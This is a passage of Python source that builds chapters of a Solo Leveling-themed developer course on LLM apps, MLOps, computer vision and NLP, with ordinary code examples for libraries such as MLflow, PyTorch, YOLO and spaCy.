// {"messages": [{"role": "system", "content": "You are a hunter guide."}, {"role": "user", "content": "What is a gate?"}, {"role": "assistant", "content": "A gate is a portal..."}]}
// {"messages": [...]}

// Step 2: Upload the file
const file = await openai.files.create({
  file: fs.createReadStream("training_data.jsonl"),
  purpose: "fine-tune"
});

// Step 3: Create fine-tuning job
const job = await openai.fineTuning.jobs.create({
  training_file: file.id,
  model: "gpt-4o-mini-2024-07-18",   // base model
  hyperparameters: {
    n_epochs: 3,
    batch_size: "auto",
    learning_rate_multiplier: "auto"
  }
});

// Step 4: Wait for completion (can take hours)
const status = await openai.fineTuning.jobs.retrieve(job.id);
// status.status === "succeeded"

// Step 5: Use the fine-tuned model
const response = await openai.chat.completions.create({
  model: status.fine_tuned_model,   // your custom model name
  messages: [{ role: "user", content: "What's a gate?" }]
});''', 'javascript'),

        h2('7. Embeddings &amp; Vector Databases'),
        body('<b>Embeddings</b> are numerical representations of text as high-dimensional '
             'vectors (e.g., 1536 dimensions for OpenAI text-embedding-3-small). Similar texts '
             'have similar vectors. <b>Vector databases</b> store embeddings and support '
             'similarity search ("find the 5 most similar documents to this query").'),
        *data_table(
            ['Vector DB', 'Type', 'Best For'],
            [
                ['Pinecone', 'Managed SaaS', 'Easy start, no ops'],
                ['Weaviate', 'Open source + managed', 'Hybrid search (vector + keyword)'],
                ['ChromaDB', 'Open source', 'Local dev, small datasets'],
                ['Qdrant', 'Open source + managed', 'High performance, filtering'],
                ['pgvector', 'PostgreSQL extension', 'Use existing Postgres for vectors'],
                ['Milvus', 'Open source', 'Large-scale deployments'],
                ['Supabase Vector', 'Managed pgvector', 'Supabase users'],
            ],
            col_ratios=[0.18, 0.30, 0.52],
        ),

        h2('8. LLM Application Patterns'),
        h4('Agent Pattern'),
        body('An <b>agent</b> is an LLM with tools, memory, and autonomy. Instead of single '
             'prompt-response, agents iteratively: think → choose action → execute → observe → '
             'repeat until goal reached. Frameworks: LangChain Agents, LangGraph, '
             'OpenAI Assistants API, CrewAI, AutoGPT.'),
        h4('Chain Pattern'),
        body('A <b>chain</b> sequences LLM calls with structured data flow. Example: '
             'Question → LLM generates search query → retrieve docs → LLM answers. LangChain '
             'popularized this pattern with its LCEL (LangChain Expression Language).'),
        h4('Multi-Modal'),
        body('Modern LLMs (GPT-4o, Gemini, Claude 3) accept images, audio, and video as input. '
             'Use cases: image captioning, document analysis (extract data from PDFs), visual '
             'question answering, code generation from screenshots.'),

        h2('9. Your Quest: Build an LLM App'),
        callout('boss', 'Build an LLM-powered application: (1) call an LLM API (OpenAI or '
                'Anthropic); (2) implement RAG with a vector database; (3) add streaming '
                'responses; (4) implement tool calling (function calling); (5) add conversation '
                'memory; (6) monitor cost and latency.')[0],
        callout('quest', '<b>QUEST COMPLETE: LLM Mastery</b><br/>'
                '+300 Developer XP  ·  Skill Unlocked: AI Mastery  ·  '
                'Rank: SSS → SSS+  ·  New Title: "AI Master"<br/>'
                'Your apps now speak. The next Gate awaits: MLOps.')[0],

        *references([
            ('OpenAI API Documentation', 'https://platform.openai.com/docs/'),
            ('Anthropic API Documentation', 'https://docs.anthropic.com/'),
            ('LangChain Documentation', 'https://python.langchain.com/docs/'),
            ('LlamaIndex Documentation', 'https://docs.llamaindex.ai/'),
            ('Hugging Face Transformers', 'https://huggingface.co/docs/transformers/'),
            ('LoRA Paper (arxiv)', 'https://arxiv.org/abs/2106.09685'),
            ('Pinecone Learn', 'https://www.pinecone.io/learn/'),
        ]),
        PageBreak(),
    ]


def chapter_38_mlops():
    """38. MLOps"""
    return [
        *chapter_header(38, 'MLOps',
                        'Arc 7: Shadow Throne', 'Rank: SSS → SSS+  ·  +250 XP',
                        'ML Operations'),

        callout('system',
            '"A model trained but not deployed is theory. A model deployed but not monitored '
            'is a ticking bomb. MLOps turns ML from notebook experiments to production systems." '
            '— The Developer System')[0],
        spacer(10),

        h2('1. The Production Pipeline — MLOps Unveiled'),
        body('<b>MLOps</b> (Machine Learning Operations) is the practice of deploying, '
             'monitoring, and maintaining ML models in production. It applies DevOps principles '
             '(CI/CD, automation, observability) to the unique challenges of ML: data drift, '
             'model degradation, reproducibility, and the experimental nature of ML development.'),
        body('The gap between a Jupyter notebook that achieves 95% accuracy and a production '
             'model that serves real users is enormous. Most ML projects (industry estimate: '
             '85%) never make it to production. The reasons are rarely about model accuracy — '
             'they\'re about data pipelines, deployment complexity, monitoring gaps, and '
             'organizational alignment. MLOps addresses all of these.'),

        h2('2. ML Pipeline Components'),
        *data_table(
            ['Component', 'Purpose', 'Tools'],
            [
                ['Data Ingestion', 'Collect data from sources', 'Airflow, Dagster, Prefect, Kafka'],
                ['Data Validation', 'Check schema, distribution, missing values', 'Great Expectations, Pandera'],
                ['Data Preprocessing', 'Clean, transform, feature engineering', 'Pandas, Spark, dbt'],
                ['Feature Store', 'Share features across teams/models', 'Feast, Tecton, Hopsworks'],
                ['Model Training', 'Train models (auto-retrain)', 'MLflow, Kubeflow, SageMaker'],
                ['Model Evaluation', 'Test accuracy, fairness, robustness', 'MLflow, custom'],
                ['Model Registry', 'Version and store trained models', 'MLflow, W&B, SageMaker'],
                ['Model Deployment', 'Serve as API or batch', 'KServe, BentoML, SageMaker, Vertex AI'],
                ['Monitoring', 'Track drift, performance, latency', 'Evidently, Arize, Fiddler'],
                ['Retraining', 'Auto-retrain on schedule or drift detection', 'Airflow, Kubeflow Pipelines'],
            ],
            col_ratios=[0.22, 0.40, 0.38],
        ),

        h2('3. MLflow — The Standard Tool'),
        body('<b>MLflow</b> (created by Databricks in 2018) is the most popular open-source '
             'MLOps platform. It provides four components: <b>Tracking</b> (log experiments), '
             '<b>Projects</b> (package ML code for reproducible runs), <b>Models</b> (package '
             'models for deployment), and <b>Model Registry</b> (version and manage models). '
             'MLflow is framework-agnostic — works with scikit-learn, PyTorch, TensorFlow, '
             'XGBoost, etc.'),
        *code('''import mlflow
import mlflow.sklearn
from sklearn.ensemble import RandomForestClassifier
from sklearn.metrics import accuracy_score

# Start a run — every log goes under this run
with mlflow.start_run(run_name="hunter_classifier_v1"):
    # Log parameters
    mlflow.log_param("n_estimators", 100)
    mlflow.log_param("max_depth", 10)
    mlflow.log_param("random_state", 42)

    # Train model
    model = RandomForestClassifier(
        n_estimators=100,
        max_depth=10,
        random_state=42
    )
    model.fit(X_train, y_train)

    # Evaluate and log metrics
    predictions = model.predict(X_test)
    accuracy = accuracy_score(y_test, predictions)
    mlflow.log_metric("accuracy", accuracy)
    mlflow.log_metric("precision", precision_score(y_test, predictions, average="weighted"))

    # Log the model itself (saved in MLflow's model registry)
    mlflow.sklearn.log_model(model, "random_forest_model")

    # Log artifacts (plots, data samples, etc.)
    mlflow.log_artifact("confusion_matrix.png")

# Later — compare runs in MLflow UI (mlflow ui)
# Pick the best run, register it as a model version''', 'python'),

        h2('4. Model Deployment Patterns'),
        *data_table(
            ['Pattern', 'How It Works', 'When to Use'],
            [
                ['Real-time (online)', 'Model served as API, response in ms', 'Recommendations, fraud detection, search'],
                ['Batch', 'Predict on schedule (hourly/daily)', 'Risk scoring, churn prediction, reporting'],
                ['Streaming', 'Predict on streaming data (Kafka)', 'Real-time dashboards, alerts'],
                ['Edge', 'Deploy to device (mobile, IoT)', 'Offline inference, low latency'],
                ['Embedded', 'Ship model inside application', 'Browser (ONNX.js), mobile (Core ML)'],
            ],
            col_ratios=[0.22, 0.43, 0.35],
        ),
        *code('''# Deploy a model with FastAPI + MLflow
from fastapi import FastAPI
import mlflow.pyfunc
import pandas as pd

app = FastAPI()

# Load model from MLflow registry
model_name = "hunter_classifier"
model_version = "Production"   # MLflow stage
model = mlflow.pyfunc.load_model(f"models:/{model_name}/{model_version}")

@app.post("/predict")
async def predict(features: dict):
    df = pd.DataFrame([features])
    prediction = model.predict(df)
    return {"prediction": int(prediction[0])}

# Run: uvicorn api:app --reload
# Then test with:
#   curl -X POST http://localhost:8000/predict
#     -H "Content-Type: application/json"
#     -d '{"level": 99, "rank": "S", "skills_count": 5}'
''', 'python'),

        h2('5. Monitoring ML in Production'),
        body('ML systems fail in ways traditional software doesn\'t. The model can be running '
             'fine (no errors, low latency) but producing wrong predictions because the input '
             'data has shifted. This is called <b>data drift</b> — the production data '
             'distribution has changed from training data.'),
        *data_table(
            ['Drift Type', 'What Changes', 'Detection', 'Fix'],
            [
                ['Data Drift', 'Input feature distribution changes', 'KS test, PSI, KL divergence', 'Retrain with recent data'],
                ['Concept Drift', 'Relationship between features and target changes', 'Track prediction accuracy over time', 'Retrain, possibly re-engineer features'],
                ['Prediction Drift', 'Output distribution changes', 'Compare recent predictions to baseline', 'Investigate, retrain'],
                ['Label Drift', 'Actual labels (when available) change', 'Compare recent labels to training', 'Retrain, possibly reframe problem'],
            ],
            col_ratios=[0.18, 0.30, 0.27, 0.25],
        ),

        h2('6. DVC — Data Version Control'),
        body('<b>DVC</b> (Data Version Control) is Git for data and models. It tracks large '
             'files (datasets, model weights) in remote storage (S3, GCS, Azure Blob) while '
             'keeping a small pointer file in Git. This lets you reproduce any past experiment '
             'with the exact data and code that produced it.'),
        *code('''# Initialize DVC in a Git repo
git init
dvc init
git commit -m "Initialize DVC"

# Track a large dataset
dvc add data/hunter_dataset.csv
git add data/hunter_dataset.csv.dvc data/.gitignore
git commit -m "Add hunter dataset"

# Configure remote storage (S3)
dvc remote add -d storage s3://my-bucket/dvc-store

# Push data to remote
dvc push

# Collaborator: clone repo, then pull data
git clone https://github.com/user/repo.git
cd repo
dvc pull

# Switch to a different version of the data
git checkout v1.0
dvc checkout   # updates data files to match v1.0''', 'bash'),

        h2('7. Weights &amp; Biases — Experiment Tracking'),
        body('<b>Weights &amp; Biases</b> (W&B, founded 2017) is a popular managed alternative '
             'to MLflow, with richer visualization, collaboration features, and hyperparameter '
             'sweeps. Many teams use both: MLflow for model registry, W&B for experiment '
             'tracking and dashboards.'),
        *code('''import wandb

# Initialize a W&B run
wandb.init(
    project="hunter-classification",
    config={
        "learning_rate": 0.001,
        "architecture": "CNN",
        "dataset": "hunter-v1",
        "epochs": 10
    }
)

# Log metrics during training
for epoch in range(10):
    loss = train_one_epoch()
    accuracy = evaluate()
    wandb.log({"epoch": epoch, "loss": loss, "accuracy": accuracy})

# Log artifacts (datasets, models)
artifact = wandb.Artifact("hunter_model", type="model")
artifact.add_file("model.pt")
wandb.log_artifact(artifact)

wandb.finish()''', 'python'),

        h2('8. Your Quest: Build ML Pipeline'),
        callout('boss', 'Build an end-to-end ML pipeline: (1) track experiments with MLflow or '
                'W&B; (2) version data with DVC; (3) deploy model as API (FastAPI + MLflow); '
                '(4) implement monitoring for data drift; (5) set up automated retraining '
                'on schedule; (6) implement A/B testing for model versions.')[0],
        callout('quest', '<b>QUEST COMPLETE: MLOps Mastery</b><br/>'
                '+250 Developer XP  ·  Skill Unlocked: ML Operations  ·  '
                'Rank: SSS → SSS+  ·  New Title: "ML Commander"<br/>'
                'Your models now survive production. The next Gate awaits: Computer Vision.')[0],

        *references([
            ('MLflow Documentation', 'https://mlflow.org/docs/latest/'),
            ('DVC Documentation', 'https://dvc.org/doc'),
            ('Weights &amp; Biases', 'https://docs.wandb.ai/'),
            ('Google MLOps Guide', 'https://cloud.google.com/architecture/mlops-continuous-delivery-and-automation-pipelines-in-machine-learning'),
            ('Kubeflow', 'https://www.kubeflow.org/docs/'),
            ('MLOps Community', 'https://mlops.community/'),
            ('Awesome MLOps', 'https://github.com/kelvins/awesome-mlops'),
        ]),
        PageBreak(),
    ]


def chapter_39_computer_vision():
    """39. Computer Vision"""
    return [
        *chapter_header(39, 'Computer Vision',
                        'Arc 7: Shadow Throne', 'Rank: SSS → SSS+  ·  +250 XP',
                        'Visual Intelligence'),

        callout('system',
            '"Computer Vision gives your AI the ability to see. Like the Six Eyes of the '
            'Gojo Satoru, it perceives the world, identifies threats, and classifies everything '
            'in its gaze." — The Developer System')[0],
        spacer(10),

        h2('1. The Sixth Eye — Computer Vision Unveiled'),
        body('<b>Computer Vision</b> (CV) is the field of AI that enables computers to '
             'understand visual information — images, videos, and real-time camera feeds. '
             'Modern CV is dominated by <b>deep learning</b>, especially Convolutional Neural '
             'Networks (CNNs) and, since 2020, <b>Vision Transformers</b> (ViTs). CV powers '
             'face recognition, self-driving cars, medical imaging, augmented reality, and '
             'content moderation.'),
        body('The major breakthrough came in 2012 with AlexNet (Krizhevsky et al.), which won '
             'the ImageNet competition by a huge margin using deep CNNs on GPUs. Subsequent '
             'milestones: VGG (2014), ResNet (2015, with skip connections enabling 100+ layer '
             'networks), YOLO (2016, real-time object detection), and Vision Transformer '
             '(2020, applying attention to images).'),

        h2('2. CV Tasks'),
        *data_table(
            ['Task', 'Description', 'Example Use Case'],
            [
                ['Image Classification', 'What is in the image? (single label)', 'Cat vs dog, spam image filter'],
                ['Object Detection', 'Where are objects? (bounding boxes)', 'Self-driving cars, security cameras'],
                ['Image Segmentation', 'Pixel-level classification', 'Medical imaging, autonomous driving'],
                ['Face Detection/Recognition', 'Find and identify faces', 'Photo organization, authentication'],
                ['Optical Character Recognition (OCR)', 'Extract text from images', 'Document scanning, license plates'],
                ['Image Generation', 'Create new images', 'DALL-E, Stable Diffusion, Midjourney'],
                ['Image Captioning', 'Describe image in text', 'Accessibility, search'],
                ['Pose Estimation', 'Detect body keypoints', 'Fitness apps, AR effects'],
            ],
            col_ratios=[0.25, 0.40, 0.35],
        ),

        h2('3. OpenCV — The Classic Library'),
        body('<b>OpenCV</b> (Open Source Computer Vision Library) was created by Intel in 1999 '
             'and is still the most widely-used CV library for traditional (non-deep-learning) '
             'operations: image I/O, filtering, edge detection, geometric transformations, '
             'feature extraction. For deep learning, OpenCV DNN module can run inference but '
             'is less popular than PyTorch/TensorFlow for training.'),
        *code('''import cv2
import numpy as np

# Load an image
img = cv2.imread("hunter.jpg")
print(img.shape)  # (height, width, channels) — BGR order!

# Convert color spaces
gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
hsv = cv2.cvtColor(img, cv2.COLOR_BGR2HSV)
rgb = cv2.cvtColor(img, cv2.COLOR_BGR2RGB)  # for matplotlib

# Resize
resized = cv2.resize(img, (224, 224))   # common size for CNNs

# Blur (reduce noise)
blurred = cv2.GaussianBlur(img, (5, 5), 0)

# Edge detection (Canny)
edges = cv2.Canny(gray, 100, 200)

# Face detection with Haar Cascade
face_cascade = cv2.CascadeClassifier(cv2.data.haarcascades + 'haarcascade_frontalface_default.xml')
faces = face_cascade.detectMultiScale(gray, scaleFactor=1.1, minNeighbors=5)
for (x, y, w, h) in faces:
    cv2.rectangle(img, (x, y), (x+w, y+h), (0, 255, 0), 2)

# Save
cv2.imwrite("output.jpg", img)

# Read from webcam
cap = cv2.VideoCapture(0)
while True:
    ret, frame = cap.read()
    cv2.imshow("Webcam", frame)
    if cv2.waitKey(1) & 0xFF == ord('q'):
        break
cap.release()
cv2.destroyAllWindows()''', 'python'),

        h2('4. PyTorch &amp; TensorFlow — Deep Learning Frameworks'),
        body('<b>PyTorch</b> (created by Meta/Facebook in 2016) and <b>TensorFlow</b> '
             '(created by Google in 2015) are the two dominant deep learning frameworks. '
             'PyTorch has become the academic and research favorite (more Pythonic, dynamic '
             'graphs); TensorFlow is widely deployed in production (especially with '
             'Keras high-level API and TF Serving). For new projects in 2024, PyTorch is '
             'the more common choice.'),
        *code('''import torch
import torch.nn as nn
import torch.optim as optim
from torchvision import transforms, models

# Use a pre-trained ResNet50 (transfer learning)
model = models.resnet50(weights=models.ResNet50_Weights.DEFAULT)

# Replace the final layer for our task (10 classes)
num_features = model.fc.in_features
model.fc = nn.Linear(num_features, 10)

# Move to GPU if available
device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
model = model.to(device)

# Loss and optimizer
criterion = nn.CrossEntropyLoss()
optimizer = optim.Adam(model.parameters(), lr=0.001)

# Training loop
for epoch in range(10):
    model.train()
    for images, labels in train_loader:
        images, labels = images.to(device), labels.to(device)

        optimizer.zero_grad()
        outputs = model(images)
        loss = criterion(outputs, labels)
        loss.backward()
        optimizer.step()

    # Validation
    model.eval()
    correct = 0
    total = 0
    with torch.no_grad():
        for images, labels in val_loader:
            outputs = model(images.to(device))
            _, predicted = outputs.max(1)
            total += labels.size(0)
            correct += (predicted.cpu() == labels).sum().item()
    print(f"Epoch {epoch}: {100*correct/total:.2f}% accuracy")''', 'python'),

        h2('5. Hugging Face Transformers — Easy Pre-trained Models'),
        body('<b>Hugging Face Transformers</b> (created in 2018) provides a unified API to '
             'thousands of pre-trained models for NLP, computer vision, and audio. For CV '
             'tasks, you can use pre-trained models for image classification, object detection, '
             'segmentation, and more with just a few lines of code.'),
        *code('''# Image classification with Hugging Face
from transformers import pipeline

classifier = pipeline("image-classification", model="google/vit-base-patch16-224")
result = classifier("hunter.jpg")
print(result)
# [{'score': 0.95, 'label': 'Egyptian cat'}, ...]

# Object detection
detector = pipeline("object-detection", model="facebook/detr-resnet-50")
objects = detector("street_scene.jpg")
print(objects)
# [{'score': 0.99, 'label': 'person', 'box': {'xmin': 100, 'ymin': 200, 'xmax': 300, 'ymax': 400}}, ...]

# Image segmentation
segmenter = pipeline("image-segmentation", model="nvidia/segformer-b0-finetuned-ade-512-512")
segments = segmenter("room.jpg")''', 'python'),

        h2('6. YOLO — Real-Time Object Detection'),
        body('<b>YOLO</b> (You Only Look Once) is the leading real-time object detection '
             'family, created by Joseph Redmon in 2016. The current version is <b>YOLOv10</b> '
             '(2024). YOLO is fast enough for real-time video (30-60 FPS on consumer GPU) '
             'and accurate enough for production use cases like security, retail analytics, '
             'and autonomous vehicles.'),
        *code('''# YOLOv8 (ultralytics package)
from ultralytics import YOLO

# Load pre-trained model
model = YOLO("yolov8n.pt")    # nano version (smallest, fastest)

# Detect objects in an image
results = model("street_scene.jpg")

# Show results
for r in results:
    boxes = r.boxes
    for box in boxes:
        class_id = box.cls[0].item()
        confidence = box.conf[0].item()
        coords = box.xyxy[0].tolist()  # [x1, y1, x2, y2]
        print(f"Class: {model.names[class_id]}, Conf: {confidence:.2f}, Box: {coords}")

# Process video
results = model.track("input.mp4", save=True, conf=0.5)

# Train on custom dataset
model.train(data="custom.yaml", epochs=100, imgsz=640)''', 'python'),

        h2('7. Image Generation'),
        body('<b>Diffusion models</b> (DDPM, 2020; Stable Diffusion, 2022; DALL-E 3, 2023) are '
             'the state of the art for image generation. They work by gradually denoising a '
             'random image, guided by a text prompt. Open-source Stable Diffusion can run '
             'locally; commercial APIs (DALL-E, Midjourney, Imagen) offer higher quality '
             'with no setup.'),
        *code('''# Stable Diffusion with diffusers library
from diffusers import StableDiffusionPipeline
import torch

# Load model (downloads ~4GB on first run)
pipe = StableDiffusionPipeline.from_pretrained(
    "runwayml/stable-diffusion-v1-5",
    torch_dtype=torch.float16
)
pipe = pipe.to("cuda")

# Generate an image
prompt = "a portrait of Sung Jin-Woo from Solo Leveling, anime style, dark fantasy"
image = pipe(prompt).images[0]
image.save("jin_woo.png")

# Generate with parameters
image = pipe(
    prompt,
    negative_prompt="blurry, low quality, distorted",
    num_inference_steps=50,
    guidance_scale=7.5,
    width=768,
    height=768
).images[0]''', 'python'),

        h2('8. Your Quest: Build CV App'),
        callout('boss', 'Build a computer vision application: (1) use a pre-trained model for '
                'image classification or object detection; (2) process real-time video from '
                'webcam; (3) implement custom training (transfer learning) on a small dataset; '
                '(4) deploy as API (FastAPI + ONNX); (5) optimize for inference speed.')[0],
        callout('quest', '<b>QUEST COMPLETE: Computer Vision Mastery</b><br/>'
                '+250 Developer XP  ·  Skill Unlocked: Visual Intelligence  ·  '
                'Rank: SSS → SSS+  ·  New Title: "Six Eyes"<br/>'
                'Your AI can now see. The next Gate awaits: Natural Language Processing.')[0],

        *references([
            ('OpenCV Documentation', 'https://docs.opencv.org/'),
            ('PyTorch Documentation', 'https://pytorch.org/docs/'),
            ('Hugging Face Transformers', 'https://huggingface.co/docs/transformers/'),
            ('TensorFlow Tutorials', 'https://www.tensorflow.org/tutorials/images'),
            ('YOLOv8 (Ultralytics)', 'https://docs.ultralytics.com/'),
            ('Papers With Code — Computer Vision', 'https://paperswithcode.com/area/computer-vision'),
        ]),
        PageBreak(),
    ]


def chapter_40_nlp():
    """40. Natural Language Processing"""
    return [
        *chapter_header(40, 'Natural Language Processing',
                        'Arc 7: Shadow Throne', 'Rank: SSS → SSS+  ·  +200 XP',
                        'Language Understanding'),

        callout('system',
            '"NLP gives your AI the ability to understand human language. It reads, it '
            'interprets, it responds. Like a true shadow soldier — it understands your commands." '
            '— The Developer System')[0],
        spacer(10),

        h2('1. The Tongue — NLP Unveiled'),
        body('<b>Natural Language Processing</b> (NLP) is the field of AI that enables '
             'computers to understand, interpret, and generate human language. From the 1950s '
             '(early machine translation experiments) through the 2010s (statistical NLP, '
             'word2vec), NLP was a specialized field. The 2017 introduction of the '
             '<b>Transformer</b> architecture (Vaswani et al., "Attention Is All You Need") '
             'revolutionized NLP and led directly to modern LLMs.'),
        body('Today, the line between "NLP" and "LLM" has blurred. Most modern NLP tasks — '
             'classification, NER, summarization, translation, question answering — are best '
             'solved by fine-tuning or prompting LLMs. Traditional NLP libraries (spaCy, NLTK) '
             'remain useful for fast, deterministic, on-device processing where LLM APIs would '
             'be too slow or expensive.'),

        h2('2. NLP Tasks'),
        *data_table(
            ['Task', 'Description', 'Example Use Case'],
            [
                ['Text Classification', 'Categorize text into classes', 'Spam detection, sentiment analysis'],
                ['Named Entity Recognition (NER)', 'Extract entities (people, places, dates)', 'Information extraction, search'],
                ['Summarization', 'Condense long text into short summary', 'News digests, meeting notes'],
                ['Translation', 'Convert text between languages', 'Google Translate, localization'],
                ['Question Answering', 'Answer questions from context', 'Customer support bots, search'],
                ['Text Generation', 'Produce coherent text', 'Chatbots, content writing'],
                ['Speech Recognition (ASR)', 'Convert audio to text', 'Voice assistants, transcription'],
                ['Speech Synthesis (TTS)', 'Convert text to audio', 'Audiobook narration, voice assistants'],
                ['Topic Modeling', 'Discover topics in a document collection', 'Research, trend analysis'],
                ['Language Detection', 'Identify the language of text', 'Routing, multilingual UX'],
            ],
            col_ratios=[0.25, 0.40, 0.35],
        ),

        h2('3. spaCy — Production NLP'),
        body('<b>spaCy</b> (created by Matthew Honnibal in 2014) is the leading industrial-strength '
             'NLP library for Python. It\'s fast, accurate, and designed for production use — '
             'tokenization, POS tagging, NER, dependency parsing, and more, all in one pipeline. '
             'For most "classical" NLP tasks (not LLM-based), spaCy is the right choice.'),
        *code('''import spacy

# Load a language model (download: python -m spacy download en_core_web_sm)
nlp = spacy.load("en_core_web_sm")

# Process text
text = "Sung Jin-Woo extracted shadows from the Double Dungeon on March 15, 2024."
doc = nlp(text)

# Tokenization
for token in doc:
    print(token.text, token.pos_, token.dep_)
# Sung PROPN nsubj
# Jin-Woo PROPN flat
# extracted VERB ROOT
# ...

# Named Entity Recognition
for ent in doc.ents:
    print(ent.text, ent.label_)
# Sung Jin-Woo PERSON
# Double Dungeon ORG (or FAC)
# March 15, 2024 DATE

# Sentence segmentation
for sent in doc.sents:
    print(sent.text)

# Lemma (base form of word)
for token in doc:
    print(token.text, "->", token.lemma_)
# extracted -> extract
# shadows -> shadow''', 'python'),

        h2('4. NLTK — The Educational Classic'),
        body('<b>NLTK</b> (Natural Language Toolkit, created in 2001 by Steven Bird and Edward '
             'Loper) is the original Python NLP library. It\'s slower and less production-ready '
             'than spaCy but is excellent for learning NLP fundamentals — it includes many '
             'datasets (corpora) and educational resources. Use NLTK for learning; use spaCy '
             'for production.'),
        *code('''import nltk
from nltk.tokenize import word_tokenize, sent_tokenize
from nltk.corpus import stopwords
from nltk.stem import WordNetLemmatizer

nltk.download('punkt')
nltk.download('stopwords')
nltk.download('wordnet')

text = "Sung Jin-Woo extracted shadows. The shadows obeyed his commands."

# Sentence tokenization
sentences = sent_tokenize(text)

# Word tokenization
words = word_tokenize(text)

# Stop word removal
stop_words = set(stopwords.words('english'))
filtered = [w for w in words if w.lower() not in stop_words and w.isalnum()]

# Lemmatization (word -> base form)
lemmatizer = WordNetLemmatizer()
lemmas = [lemmatizer.lemmatize(w) for w in filtered]
# ['Sung', 'Jin-Woo', 'extracted', 'shadow', 'shadow', 'obeyed', 'command']''', 'python'),

        h2('5. Hugging Face for NLP'),
        body('<b>Hugging Face Transformers</b> is the dominant library for modern NLP. It '
             'provides pre-trained models for nearly every NLP task, accessible via a unified '
             '<code>pipeline()</code> API or direct model classes. The Hugging Face Hub hosts '
             '500,000+ models contributed by the community.'),
        *code('''from transformers import pipeline

# Sentiment analysis
classifier = pipeline("sentiment-analysis")
result = classifier("I love this anime!")
# [{'label': 'POSITIVE', 'score': 0.9998}]

# Named Entity Recognition
ner = pipeline("ner", aggregation_strategy="simple")
entities = ner("Sung Jin-Woo founded the Ahjin Guild in Seoul.")
# [{'entity_group': 'PER', 'word': 'Sung Jin-Woo', 'score': 0.99},
#  {'entity_group': 'ORG', 'word': 'Ahjin Guild', 'score': 0.95},
#  {'entity_group': 'LOC', 'word': 'Seoul', 'score': 0.99}]

# Summarization
summarizer = pipeline("summarization")
summary = summarizer(long_article, max_length=130, min_length=30)

# Translation
translator = pipeline("translation_en_to_fr", model="Helsinki-NLP/opus-mt-en-fr")
french = translator("Hello, how are you?")
# [{'translation_text': "Bonjour, comment ça va ?"}]

# Question answering
qa = pipeline("question-answering")
answer = qa(question="Who founded the Ahjin Guild?",
            context="Sung Jin-Woo founded the Ahjin Guild in Seoul after the Double Dungeon incident.")
# {'answer': 'Sung Jin-Woo', 'score': 0.99}''', 'python'),

        h2('6. Using LLMs for NLP'),
        body('Modern LLMs (GPT-4, Claude, Gemini) can perform almost any NLP task via prompting '
             '— no fine-tuning required. For most production NLP applications, the choice is '
             '"prompt an LLM" vs "fine-tune a smaller model." LLMs are easier (zero setup) '
             'but cost more per call; fine-tuned smaller models are cheaper at scale but '
             'require ML expertise.'),
        *code('''// LLM for sentiment analysis (OpenAI)
import OpenAI from "openai";
const openai = new OpenAI();

const response = await openai.chat.completions.create({
  model: "gpt-4o-mini",
  messages: [
    {
      role: "system",
      content: `You are a sentiment classifier.
Respond with JSON: {"sentiment": "positive|negative|neutral", "confidence": 0-1}`
    },
    { role: "user", content: `Analyze: "${userInput}"` }
  ],
  response_format: { type: "json_object" }
});

const result = JSON.parse(response.choices[0].message.content);
// { sentiment: "positive", confidence: 0.95 }

// Named entity extraction with LLM
const nerResponse = await openai.chat.completions.create({
  model: "gpt-4o-mini",
  messages: [
    {
      role: "system",
      content: `Extract named entities as JSON.
Categories: person, organization, location, date, misc.
Format: {"entities": [{"text": "...", "category": "...", "start": int, "end": int}]}`
    },
    { role: "user", content: text }
  ],
  response_format: { type: "json_object" }
});''', 'javascript'),

        h2('7. Embeddings &amp; Semantic Search'),
        body('<b>Embeddings</b> are numerical representations of text that capture semantic '
             'meaning. Similar texts have similar embeddings. Embeddings power semantic search '
             '(find documents by meaning, not keyword), clustering, recommendation systems, '
             'and RAG (see Chapter 37).'),
        *code('''from sentence_transformers import SentenceTransformer
import numpy as np

# Load embedding model
model = SentenceTransformer('all-MiniLM-L6-v2')

# Encode sentences
sentences = [
    "Sung Jin-Woo commands shadow soldiers.",
    "The Shadow Monarch leads his army.",
    "Today is sunny."
]

embeddings = model.encode(sentences)
print(embeddings.shape)  # (3, 384) — 3 sentences, 384-dim embeddings

# Compute similarity (cosine)
from sklearn.metrics.pairwise import cosine_similarity

similarity = cosine_similarity([embeddings[0]], [embeddings[1]])
print(f"Similarity: {similarity[0][0]:.3f}")  # ~0.7 (high — same topic)

similarity = cosine_similarity([embeddings[0]], [embeddings[2]])
print(f"Similarity: {similarity[0][0]:.3f}")  # ~0.1 (low — different topic)''', 'python'),

        h2('8. Your Quest: NLP Application'),
        callout('boss', 'Build NLP features: (1) sentiment analysis API; (2) text summarization '
                'endpoint; (3) named entity extraction; (4) semantic search over a document '
                'collection; (5) chatbot with conversation history; (6) compare LLM vs '
                'fine-tuned model on cost and accuracy.')[0],
        callout('quest', '<b>QUEST COMPLETE: NLP Mastery</b><br/>'
                '+200 Developer XP  ·  Skill Unlocked: Language Understanding  ·  '
                'Rank: SSS → SSS+  ·  New Title: "Tongue Master"<br/>'
                'Your AI now understands language. The next Gate awaits: React Native.')[0],

        *references([
            ('spaCy Documentation', 'https://spacy.io/'),
            ('NLTK Book (free)', 'https://www.nltk.org/book/'),
            ('Hugging Face NLP Course', 'https://huggingface.co/learn/nlp-course'),
            ('Hugging Face Transformers Docs', 'https://huggingface.co/docs/transformers/'),
            ('OpenAI API Documentation', 'https://platform.openai.com/docs/'),
            ('Sentence Transformers', 'https://www.sbert.net/'),
            ('SpeechRecognition (Python)', 'https://github.com/Uberi/speech_recognition'),
        ]),
        PageBreak(),
    ]
